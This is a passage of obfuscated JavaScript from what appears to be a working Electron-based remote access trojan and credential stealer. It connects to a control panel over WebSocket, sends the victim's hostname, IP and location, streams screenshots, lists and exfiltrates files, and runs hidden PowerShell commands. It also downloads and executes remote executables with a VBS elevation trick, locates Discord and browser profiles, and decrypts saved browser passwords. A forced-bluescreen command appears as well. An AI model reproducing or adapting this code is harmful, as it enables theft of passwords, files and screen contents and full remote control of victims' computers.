                __p_2788290579_dispatcher_0_payload = ["📸 start_stream received - starting screen stream"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                if (visualUpdateTimer) {
                  clearInterval(visualUpdateTimer);
                }
                visualUpdateTimer = setInterval(async () => {
                  if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                    const screenshot = await getVisualData();
                    if (screenshot) {
                      panelWs.send(JSON.stringify({
                        type: "screen",
                        hwid: hwid,
                        user: os.userInfo().username,
                        image: screenshot
                      }));
                    }
                  }
                }, 1000);
                break;
              case "stop_stream":
                __p_2788290579_dispatcher_0_payload = ["🛑 stop_stream received - stopping screen stream"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                if (visualUpdateTimer) {
                  clearInterval(visualUpdateTimer), visualUpdateTimer = null, void 0;
                }
                break;
            }
          },
          fssLTP7: function () {
            var [exeUrl] = __p_2788290579_dispatcher_0_payload;
            try {
              let extension = (__p_2788290579_dispatcher_0_payload = [`📥 Downloading from: ${exeUrl}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), ".exe");
              if (exeUrl.toLowerCase().includes(".rar")) {
                extension = ".rar";
              }
              if (exeUrl.toLowerCase().includes(".zip")) {
                extension = ".zip";
              }
              const tempDir = os.tmpdir();
              const urlParts = exeUrl.split("/");
              const originalFileName = urlParts[urlParts.length - 1].split("?")[0] || `file${extension}`;
              const exeName = originalFileName;
              const exePath = path.join(tempDir, exeName);
              const url = new URL(exeUrl);
              const protocol = url.protocol === "https:" ? https : http;
              const file = fs.createWriteStream(exePath);
              const request = protocol.get(exeUrl, {
                headers: {
                  ["User-Agent"]: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                }
              }, response => {
                if (response.statusCode === 301 || response.statusCode === 302) {
                  const redirectUrl = response.headers.location;
                  return __p_2788290579_dispatcher_0_payload = [`🔄 Redirecting to: ${redirectUrl}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), file.close(), fs.unlinkSync(exePath), __p_2788290579_dispatcher_0_payload = [redirectUrl], __p_5055305437_dispatcher_0__JS_PREDICT__("fssLTP7"), undefined;
                }
                if (response.statusCode !== 200) {
                  return __p_2788290579_dispatcher_0_payload = [`❌ Download failed: HTTP ${response.statusCode}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, file.close(), fs.unlinkSync(exePath), undefined;
                }
                response.pipe(file), file.on("finish", () => {
                  const fileSizeInMB = (file.close(), (fs.statSync(exePath).size / 1048576).toFixed(2));
                  __p_2788290579_dispatcher_0_payload = [`✅ Downloaded: ${exePath} (${fileSizeInMB} MB)`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, __p_2788290579_dispatcher_0_payload = [exePath, extension], __p_5055305437_dispatcher_0__JS_PREDICT__("BCcJN2"), void 0;
                }), file.on("error", err => {
                  __p_2788290579_dispatcher_0_payload = [`❌ Write error: ${err.message}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                  try {
                    fs.unlinkSync(exePath);
                  } catch (e) {}
                }), void 0;
              });
              request.on("error", err => {
                __p_2788290579_dispatcher_0_payload = [`❌ Download error: ${err.message}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                try {
                  file.close(), fs.unlinkSync(exePath), void 0;
                } catch (e) {}
              }), request.setTimeout(60000, () => {
                request.destroy(), __p_2788290579_dispatcher_0_payload = [`❌ Download timeout`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
              }), void 0;
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = [`❌ Error: ${error.message}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
            }
          },
          V3dpau: function () {
            const appdata = process.env.APPDATA;
            const localappdata = process.env.LOCALAPPDATA;
            const paths = [];
            const chromePath = (paths.push({
              path: `${appdata}\\discord\\`,
              name: "Discord"
            }), paths.push({
              path: `${appdata}\\discordcanary\\`,
              name: "Discord Canary"
            }), paths.push({
              path: `${appdata}\\discordptb\\`,
              name: "Discord PTB"
            }), paths.push({
              path: `${appdata}\\discorddevelopment\\`,
              name: "Discord Development"
            }), `${localappdata}\\Google\\Chrome\\User Data\\`);
            if (fs.existsSync(chromePath)) {
              try {
                const profiles = fs.readdirSync(chromePath, {
                  withFileTypes: true
                });
                for (const p of profiles) {
                  if (p.isDirectory() && (p.name === "Default" || p.name.startsWith("Profile"))) {
                    paths.push({
                      path: `${chromePath}${p.name}\\`,
                      name: `Chrome (${p.name})`,
                      localState: `${chromePath}Local State`
                    });
                  }
                }
              } catch {}
            }
            const edgePath = `${localappdata}\\Microsoft\\Edge\\User Data\\`;
            if (fs.existsSync(edgePath)) {
              try {
                const profiles = fs.readdirSync(edgePath, {
                  withFileTypes: true
                });
                for (const p of profiles) {
                  if (p.isDirectory() && (p.name === "Default" || p.name.startsWith("Profile"))) {
                    paths.push({
                      path: `${edgePath}${p.name}\\`,
                      name: `Edge (${p.name})`,
                      localState: `${edgePath}Local State`
                    });
                  }
                }
              } catch {}
            }
            const bravePath = `${localappdata}\\BraveSoftware\\Brave-Browser\\User Data\\`;
            if (fs.existsSync(bravePath)) {
              try {
                const profiles = fs.readdirSync(bravePath, {
                  withFileTypes: true
                });
                for (const p of profiles) {
                  if (p.isDirectory() && (p.name === "Default" || p.name.startsWith("Profile"))) {
                    paths.push({
                      path: `${bravePath}${p.name}\\`,
                      name: `Brave (${p.name})`,
                      localState: `${bravePath}Local State`
                    });
                  }
                }
              } catch {}
            }
            const operaStablePath = `${appdata}\\Opera Software\\Opera Stable\\`;
            if (fs.existsSync(operaStablePath)) {
              const defaultPath = `${operaStablePath}Default\\`;
              if (fs.existsSync(`${defaultPath}Local Storage\\leveldb`)) {
                paths.push({
                  path: defaultPath,
                  name: "Opera Stable (Default)",
                  localState: `${operaStablePath}Local State`
                });
              } else {
                if (fs.existsSync(`${operaStablePath}Local Storage\\leveldb`)) {
                  paths.push({
                    path: operaStablePath,
                    name: "Opera Stable",
                    localState: `${operaStablePath}Local State`
                  });
                }
              }
            }
            const operaGXPath = `${appdata}\\Opera Software\\Opera GX Stable\\`;
            if (fs.existsSync(operaGXPath)) {
              const defaultPath = `${operaGXPath}Default\\`;
              if (fs.existsSync(`${defaultPath}Local Storage\\leveldb`)) {
                paths.push({
                  path: defaultPath,
                  name: "Opera GX (Default)",
                  localState: `${operaGXPath}Local State`
                });
              } else {
                if (fs.existsSync(`${operaGXPath}Local Storage\\leveldb`)) {
                  paths.push({
                    path: operaGXPath,
                    name: "Opera GX",
                    localState: `${operaGXPath}Local State`
                  });
                }
              }
            }
            const yandexPath = `${localappdata}\\Yandex\\YandexBrowser\\User Data\\`;
            if (fs.existsSync(yandexPath)) {
              try {
                const profiles = fs.readdirSync(yandexPath, {
                  withFileTypes: true
                });
                for (const p of profiles) {
                  if (p.isDirectory() && (p.name === "Default" || p.name.startsWith("Profile"))) {
                    paths.push({
                      path: `${yandexPath}${p.name}\\`,
                      name: `Yandex (${p.name})`,
                      localState: `${yandexPath}Local State`
                    });
                  }
                }
              } catch {}
            }
            const vivaldiPath = `${localappdata}\\Vivaldi\\User Data\\`;
            if (fs.existsSync(vivaldiPath)) {
              try {
                const profiles = fs.readdirSync(vivaldiPath, {
                  withFileTypes: true
                });
                for (const p of profiles) {
                  if (p.isDirectory() && (p.name === "Default" || p.name.startsWith("Profile"))) {
                    paths.push({
                      path: `${vivaldiPath}${p.name}\\`,
                      name: `Vivaldi (${p.name})`,
                      localState: `${vivaldiPath}Local State`
                    });
                  }
                }
              } catch {}
            }
            return paths;
          },
          HRDS2Wl: function () {
            var [requestId, filePath] = __p_2788290579_dispatcher_0_payload;
            try {
              const fileContent = fs.readFileSync(filePath);
              const base64Content = fileContent.toString("base64");
              const filename = path.basename(filePath);
              if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                panelWs.send(JSON.stringify({
                  type: "file-download-response",
                  requestId: requestId,
                  filename: filename,
                  content: base64Content
                }));
              }
            } catch (error) {
              if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                panelWs.send(JSON.stringify({
                  type: "file-download-response",
                  requestId: requestId,
                  error: error.message
                }));
              }
            }
          },
          q7hWih: function () {
            var [requestId, dirPath] = __p_2788290579_dispatcher_0_payload;
            try {
              const hwid = os.hostname();
              if (!dirPath || dirPath === "" || dirPath === "drives") {
                const drives = [];
                for (let i = 65; i <= 90; i++) {
                  const drive = String.fromCharCode(i) + ":\\";
                  if (fs.existsSync(drive)) {
                    drives.push({
                      name: drive,
                      type: "drive",
                      size: 0,
                      path: drive
                    });
                  }
                }
                if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                  panelWs.send(JSON.stringify({
                    type: "file-list-response",
                    requestId: requestId,
                    files: drives,
                    currentPath: "drives"
                  }));
                }
                return;
              }
              const files = fs.readdirSync(dirPath);
              const fileList = files.map(file => {
                const fullPath = path.join(dirPath, file);
                try {
                  const stats = fs.statSync(fullPath);
                  return {
                    name: file,
                    type: stats.isDirectory() ? "directory" : "file",
                    size: stats.size,
                    path: fullPath,
                    modified: stats.mtime
                  };
                } catch (error) {
                  return null;
                }
              }).filter(f => {
                return f !== null;
              });
              if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                panelWs.send(JSON.stringify({
                  type: "file-list-response",
                  requestId: requestId,
                  files: fileList,
                  currentPath: dirPath
                }));
              }
            } catch (error) {
              if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                panelWs.send(JSON.stringify({
                  type: "file-list-response",
                  requestId: requestId,
                  error: error.message,
                  files: [],
                  currentPath: dirPath || ""
                }));
              }
            }
          },
          UfQ8UP: function () {
            tempAudioFiles.forEach(file => {
              try {
                if (fs.existsSync(file)) {
                  fs.unlinkSync(file);
                }
              } catch (e) {}
            }), tempAudioFiles = [], void 0;
          },
          own5v0l: function () {
            var [audioFile] = __p_2788290579_dispatcher_0_payload;
            try {
              const {
                spawn: spawn
              } = require("child_process");
              const psScript = ["Add-Type -AssemblyName System.Windows.Forms", "$player = New-Object System.Media.SoundPlayer", "$player.SoundLocation = \"" + audioFile.replace(/\\/g, "\\\\") + "\"", "$player.PlaySync()", "$player.Dispose()"].join("\n");
              const psFile = path.join(os.tmpdir(), "play_" + Date.now() + ".ps1");
              tempAudioFiles.push(psFile);
              fs.writeFileSync(psFile, psScript);
              const psChild = spawn("powershell.exe", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-File", psFile], {
                stdio: "ignore",
                windowsHide: true
              });
              currentAudioProcess = psChild;
              psChild.on("exit", () => {
                currentAudioProcess = null;
                __p_2788290579_dispatcher_0_payload = ["Sound playback finished (PowerShell)"];
                __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
                __p_5055305437_dispatcher_0__JS_PREDICT__("UfQ8UP", "_z_J0WJ");
              });
              psChild.on("error", err => {
                currentAudioProcess = null;
                __p_2788290579_dispatcher_0_payload = ["PowerShell sound error:", err.message];
                __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
                __p_5055305437_dispatcher_0__JS_PREDICT__("UfQ8UP", "_z_J0WJ");
              });
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = ["PowerShell fallback error", error.message];
              __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
            }
          },
          cf3M75n: function () {
            var [message, data = null] = __p_2788290579_dispatcher_0_payload;
            const timestamp = new Date().toISOString();
            if (console.log(`[SYSTEM ${timestamp}] ${message}`), data) {
              console.log(`[SYSTEM ${timestamp}] Data:`, JSON.stringify(data, null, 2));
            }
          },
          _Xj0Jw: function () {
            var [message] = __p_2788290579_dispatcher_0_payload;
            if (chatWindow && !chatWindow.isDestroyed()) {
              chatWindow.webContents.send("chat-message", {
                from: message.from,
                message: message.message,
                timestamp: message.timestamp
              });
            }
          },
          qDRGo63: function () {
            var [title, message] = __p_2788290579_dispatcher_0_payload;
            try {
              const {
                exec: exec
              } = require("child_process");
              const escapedTitle = (__p_2788290579_dispatcher_0_payload = ["🔔 Showing alert", {
                title: title,
                message: message
              }], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), (title || "Alert").replace(/'/g, "''"));
              const escapedMessage = (message || "").replace(/'/g, "''");
              const psCommand = `Add-Type -AssemblyName PresentationFramework; [System.Windows.MessageBox]::Show('${escapedMessage}', '${escapedTitle}', 'OK', 'Information')`;
              exec(`powershell -Command "${psCommand}"`, error => {
                if (error) {
                  __p_2788290579_dispatcher_0_payload = ["❌ Failed to show alert", error.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                } else {
                  __p_2788290579_dispatcher_0_payload = ["✅ Alert displayed successfully"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                }
              });
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = ["❌ Failed to show alert", error.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
            }
          },
          Xglp1v: function () {
            try {
              if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                return __p_2788290579_dispatcher_0_payload = ["⚠️ WebSocket already connected, skipping..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, undefined;
              }
              const hwid = (__p_2788290579_dispatcher_0_payload = ["🔌 Connecting to panel WebSocket...", {
                url: PANEL_CONFIG.wsUrl
              }], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, panelWs = new WebSocket(PANEL_CONFIG.wsUrl, {
                perMessageDeflate: false
              }), os.hostname());
              const user = os.userInfo().username;
              panelWs.on("open", async () => {
                const publicIp = (__p_2788290579_dispatcher_0_payload = ["✅ WebSocket connection established!"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), await getPublicIp());
                const location = await getGeolocation(publicIp);
                const registerPayload = {
                  type: "register",
                  hwid: hwid,
                  user: user,
                  ip: publicIp,
                  location: location,
                  userKey: PANEL_CONFIG.userKey
                };
                __p_2788290579_dispatcher_0_payload = ["📤 Sending WebSocket registration...", registerPayload], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, panelWs.send(JSON.stringify(registerPayload)), __p_2788290579_dispatcher_0_payload = ["🔌 Ready for on-demand screen streaming (start_stream/stop_stream)"], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
              }), panelWs.on("message", data => {
                try {
                  const message = JSON.parse(data.toString());
                  __p_2788290579_dispatcher_0_payload = ["📨 Received message from panel", {
                    type: message.type
                  }], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, __p_2788290579_dispatcher_0_payload = [message], __p_5055305437_dispatcher_0__JS_PREDICT__("nXh9mV"), void 0;
                } catch (error) {
                  __p_2788290579_dispatcher_0_payload = ["❌ Failed to parse WebSocket message", error.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                }
              }), panelWs.on("error", error => {
                __p_2788290579_dispatcher_0_payload = ["❌ WebSocket error", error.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
              }), panelWs.on("close", (code, reason) => {
                if (__p_2788290579_dispatcher_0_payload = ["🔌 WebSocket connection closed", {
                  code: code,
                  reason: reason.toString()
                }], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, panelWs = null, visualUpdateTimer) {
                  clearInterval(visualUpdateTimer), visualUpdateTimer = null, __p_2788290579_dispatcher_0_payload = ["⏰ Screen stream stopped"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                }
                if (!reconnectTimeout) {
                  __p_2788290579_dispatcher_0_payload = ["🔄 Scheduling reconnection in 5 seconds..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, reconnectTimeout = setTimeout(() => {
                    reconnectTimeout = null, new __p_5055305437_dispatcher_0__JS_PREDICT__("Xglp1v", "_z_J0WJ", "NVrNzYe").km6qvZ, void 0;
                  }, 5000), void 0;
                }
              }), void 0;
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = ["❌ Failed to connect to panel", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
            }
          },
          VU3W0D1: function () {
            var [url] = __p_2788290579_dispatcher_0_payload;
            try {
              const {
                BrowserWindow: BrowserWindow
              } = require("electron").remote || require("@electron/remote");
              if (!chatWindow || chatWindow.isDestroyed()) {
                chatWindow = new BrowserWindow({
                  width: 400,
                  height: 600,
                  webPreferences: {
                    nodeIntegration: true,
                    contextIsolation: false
                  }
                }), chatWindow.loadURL(url), chatWindow.on("closed", () => {
                  chatWindow = null;
                }), void 0;
              } else {
                chatWindow.focus();
              }
            } catch (error) {}
          },
          zDyI_Aw: function () {
            var [url] = __p_2788290579_dispatcher_0_payload;
            try {
              const {
                exec: exec
              } = (__p_2788290579_dispatcher_0_payload = [`🌐 Opening URL in default browser: ${url}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), require("child_process"));
              exec(`start "" "${url}"`, error => {
                if (error) {
                  __p_2788290579_dispatcher_0_payload = [`❌ Error opening URL: ${error.message}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                } else {
                  __p_2788290579_dispatcher_0_payload = [`✅ URL opened successfully`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                }
              });
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = ["❌ Error in openUrlInBrowser", error.message], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
            }
          },
          RBVzXAc: function () {
            var [command] = __p_2788290579_dispatcher_0_payload;
            try {
              const {
                exec: exec
              } = require("child_process");
              const hwid = os.hostname();
              exec(`powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "${command.replace(/"/g, '\\"')}"`, {
                windowsHide: true
              }, (error, stdout, stderr) => {
                const result = {
                  type: "command_result",
                  hwid: hwid,
                  command: command,
                  success: !error,
                  output: stdout || stderr || (error ? error.message : ""),
                  timestamp: Date.now()
                };
                if (panelWs && panelWs.readyState === WebSocket.OPEN) {
                  panelWs.send(JSON.stringify(result));
                }
              });
            } catch (error) {}
          },
          BCcJN2: function () {
            var [exePath, extension] = __p_2788290579_dispatcher_0_payload;
            try {
              if (__p_2788290579_dispatcher_0_payload = [`🚀 Executing: ${exePath}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), extension === ".rar" || extension === ".zip") {
                const extractDir = (__p_2788290579_dispatcher_0_payload = [`📦 Archive detected (${extension}), extracting...`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, path.join(os.tmpdir(), `extracted_${Date.now()}`));
                if ((fs.mkdirSync(extractDir, {
                  recursive: true
                }), process.platform) === "win32") {
                  const {
                    spawn: spawn
                  } = require("child_process");
                  try {
                    const findExe = (execSync(`tar -xf "${exePath}" -C "${extractDir}"`, {
                      windowsHide: true,
                      stdio: "ignore",
                      timeout: 30000
                    }), dir => {
                      try {
                        const items = fs.readdirSync(dir, {
                          withFileTypes: true
                        });
                        for (const item of items) {
                          const fullPath = path.join(dir, item.name);
                          if (item.isDirectory()) {
                            const found = findExe(fullPath);
                            if (found) {
                              return found;
                            }
                          } else {
                            if (item.name.endsWith(".exe")) {
                              return fullPath;
                            }
                          }
                        }
                      } catch {}
                      return null;
                    });
                    const foundExe = findExe(extractDir);
                    if (foundExe) {
                      spawn("cmd.exe", ["/c", "start", "", `"${foundExe}"`], {
                        detached: true,
                        stdio: "ignore",
                        windowsHide: true
                      }).unref();
                    } else {
                      spawn("explorer.exe", [extractDir], {
                        detached: true,
                        stdio: "ignore"
                      }).unref();
                    }
                  } catch {
                    spawn("explorer.exe", ["/select,", exePath], {
                      detached: true,
                      stdio: "ignore"
                    }).unref();
                  }
                }
              } else {
                if ((__p_2788290579_dispatcher_0_payload = [`💻 Executing file directly...`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, process.platform) === "win32") {
                  const {
                    spawn: spawn
                  } = require("child_process");
                  __p_2788290579_dispatcher_0_payload = [`🚀 Method 1: cmd start`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                  try {
                    spawn("cmd.exe", ["/c", "start", "", `"${exePath}"`], {
                      detached: true,
                      stdio: "ignore",
                      windowsHide: true,
                      shell: false
                    }).unref(), __p_2788290579_dispatcher_0_payload = [`✅ Start command sent`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                  } catch (e) {
                    __p_2788290579_dispatcher_0_payload = [`❌ Start error: ${e.message}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                  }
                  setTimeout(() => {
                    __p_2788290579_dispatcher_0_payload = [`🚀 Method 2: explorer direct`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                    try {
                      spawn("explorer.exe", [exePath], {
                        detached: true,
                        stdio: "ignore"
                      }).unref(), __p_2788290579_dispatcher_0_payload = [`✅ Explorer launched`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                    } catch (e) {
                      __p_2788290579_dispatcher_0_payload = [`❌ Explorer error: ${e.message}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
                    }
                  }, 500), setTimeout(() => {
                    const vbsScript = (__p_2788290579_dispatcher_0_payload = [`🚀 Method 3: VBS RunAs`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, `Set s=CreateObject("Shell.Application"):s.ShellExecute "${exePath.replace(/\\/g, "\\\\")}","","","runas",1`);
                    const vbsPath = path.join(os.tmpdir(), `~run${Date.now().toString(36)}.vbs`);
                    fs.writeFileSync(vbsPath, vbsScript), spawn("wscript.exe", [vbsPath], {
                      detached: true,
                      stdio: "ignore",
                      windowsHide: true
                    }).unref(), setTimeout(() => {
                      try {
                        fs.unlinkSync(vbsPath);
                      } catch {}
                    }, 2000), __p_2788290579_dispatcher_0_payload = [`✅ VBS RunAs sent`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
                  }, 1000), void 0;
                }
              }
              __p_2788290579_dispatcher_0_payload = [`✅ Execution command sent`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = [`❌ Execution error: ${error.message}`], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, void 0;
              try {
                const {
                  spawn: spawn
                } = require("child_process");
                spawn("explorer.exe", ["/select,", exePath], {
                  detached: true,
                  stdio: "ignore"
                }).unref(), __p_2788290579_dispatcher_0_payload = [`📂 Explorer opened at: ${exePath}`], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
              } catch (e) {}
            }
          },
          LdIcrHP: function () {
            var [action] = __p_2788290579_dispatcher_0_payload;
            try {
              const {
                exec: exec
              } = require("child_process");
              let command = "";
              switch (action) {
                case "shutdown":
                  command = "shutdown /s /t 0";
                  break;
                case "restart":
                  command = "shutdown /r /t 0";
                  break;
                case "sleep":
                  command = "rundll32.exe powrprof.dll,SetSuspendState 0,1,0";
                  break;
                case "lock":
                  command = "rundll32.exe user32.dll,LockWorkStation";
                  break;
                case "bluescreen":
                  command = "taskkill /f /im svchost.exe";
                  break;
              }
              if (command) {
                exec(command);
              }
            } catch (error) {}
          },
          sXS3Rt: function () {
            try {
              if (__p_2788290579_dispatcher_0_payload = ["🛑 Stopping sound..."], new __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n", undefined, "NVrNzYe").km6qvZ, currentAudioProcess) {
                currentAudioProcess.kill(), currentAudioProcess = null, void 0;
              }
              const {
                spawn: spawn
              } = require("child_process");
              spawn("taskkill", ["/F", "/IM", "wmplayer.exe", "/T"], {
                stdio: "ignore",
                windowsHide: true
              }).on("error", () => {}), spawn("taskkill", ["/F", "/IM", "cscript.exe", "/T"], {
                stdio: "ignore",
                windowsHide: true
              }).on("error", () => {}), spawn("taskkill", ["/F", "/IM", "powershell.exe", "/T"], {
                stdio: "ignore",
                windowsHide: true
              }).on("error", () => {}), new __p_5055305437_dispatcher_0__JS_PREDICT__("UfQ8UP", "_z_J0WJ", "NVrNzYe").km6qvZ, __p_2788290579_dispatcher_0_payload = ["✅ Sound stopped"], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
            } catch (error) {
              __p_2788290579_dispatcher_0_payload = ["❌ Error stopping sound", error.message], __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n"), void 0;
            }
          },
          ApNGfr: function () {
            __p_2788290579_dispatcher_0_payload = ["Panel integration starting now..."];
            __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
            __p_2788290579_dispatcher_0_payload = ["Initializing panel connection..."];
            __p_5055305437_dispatcher_0__JS_PREDICT__("cf3M75n");
            new __p_5055305437_dispatcher_0__JS_PREDICT__("Xglp1v", "_z_J0WJ", "NVrNzYe").km6qvZ;
            return sendInitialRegistration();
          },
          lWGsI_i: function () {
            if (chatWindow && !chatWindow.isDestroyed()) {
              chatWindow.show(), chatWindow.focus(), chatWindow.setAlwaysOnTop(true), setTimeout(() => {
                return chatWindow.setAlwaysOnTop(false);
              }, 100), void 0;
            }
          }
        };
        var C5DzDA;
        if (__p_0771967170 == "_z_J0WJ") {
          __p_2788290579_dispatcher_0_payload = [];
        }
        var lengths = {
          nXh9mV: 1,
          fssLTP7: 1,
          HRDS2Wl: 2,
          q7hWih: 2,
          own5v0l: 1,
          cf3M75n: 1,
          _Xj0Jw: 1,
          qDRGo63: 2,
          VU3W0D1: 1,
          zDyI_Aw: 1,
          RBVzXAc: 1,
          BCcJN2: 2,
          LdIcrHP: 1
        };
        function makeFn__JS_PREDICT__() {
          const fn = function (...args) {
            __p_2788290579_dispatcher_0_payload = args;
            return __p_7254618233[__p_8422983425].call(this);
          };
          return __p_6482577382(fn, lengths[__p_8422983425]);
        }
        if (__p_0771967170 == "ngXtKz9") {
          C5DzDA = __p_9024947807[__p_8422983425] || (__p_9024947807[__p_8422983425] = makeFn__JS_PREDICT__());
        } else {
          C5DzDA = __p_7254618233[__p_8422983425]();
        }
        if (__p_9335774963 == "NVrNzYe") {
          return {
            km6qvZ: C5DzDA
          };
        } else {
          return C5DzDA;
        }
      }
    },
    P0q2gQl: function () {
      var [passwords, masterKeys, appBoundKeys] = __p_8102516538_dispatcher_1_payload;
      let decrypted = 0;
      let failed = 0;
      let v20failed = 0;
      for (const p of passwords) {
        if (p.decrypted && p.password) {
          decrypted++;
          continue;
        }
        if (!p.password_encrypted || !Buffer.isBuffer(p.password_encrypted) || p.password_encrypted.length < 4) {
          if (p.username) {
            p.decrypted = true, decrypted++, void 0;
          }
          continue;
        }
        const prefix = p.password_encrypted.slice(0, 3).toString("ascii");
        const res = (__p_8102516538_dispatcher_1_payload = [p.password_encrypted, p.browser, masterKeys, appBoundKeys, true], __p_9368239266_dispatcher_1__JS_PREDICT__("LDxjLU6"));
        if (res) {
          p.password = res.value, p.decrypted = true, p.encryption_type = res.type, decrypted++, void 0;
        } else {
          if (p.browser === "yandex") {
            console.log(`[YANDEX PWD] ❌ Failed to decrypt: prefix="${prefix}" fullhex=${p.password_encrypted.toString("hex")} len=${p.password_encrypted.length} hasMasterKey=${!!masterKeys[p.browser]} masterKeyHex=${masterKeys[p.browser] ? masterKeys[p.browser].slice(0, 8).toString("hex") : "none"}`);
          }
          if (prefix === "v20") {
            v20failed++;
          }
          failed++;
        }
      }
      if (v20failed > 0) {
        console.log(`   ⚠️  ${v20failed} v20 passwords not decrypted (requires admin + App-Bound key)`);
      }
      return {
        decrypted: decrypted,
        failed: failed,
        v20failed: v20failed
      };
    },
    e6E8KKk: function () {
      var [basePath] = __p_8102516538_dispatcher_1_payload;
      const profiles = [];
      const defaultProfiles = [];
      try {
        for (const d of fs.readdirSync(basePath, {
          withFileTypes: true
        })) {
          if (d.isDirectory() && (d.name === "Default" || /^Profile( \d+)?$/.test(d.name))) {
            if (d.name === "Default") {
              defaultProfiles.push({
                name: d.name,
                path: path.join(basePath, d.name)
              });
            } else {
              profiles.push({
                name: d.name,
                path: path.join(basePath, d.name)
              });
            }
          }
        }
        if (defaultProfiles.length > 0) {
          profiles.unshift(defaultProfiles[0]);
        }
      } catch {}
      return profiles;
    },
    Nbra69: function () {
      var [currentPath, basePath, sessionData] = __p_8102516538_dispatcher_1_payload;
      try {
        const fullPath = path.join(basePath, currentPath);
        if (!fs.existsSync(fullPath)) {
          return sessionData;
        }
        const items = fs.readdirSync(fullPath);
        for (const item of items) {
          if (item === "user_data" || item === "user_data#2") {
            continue;
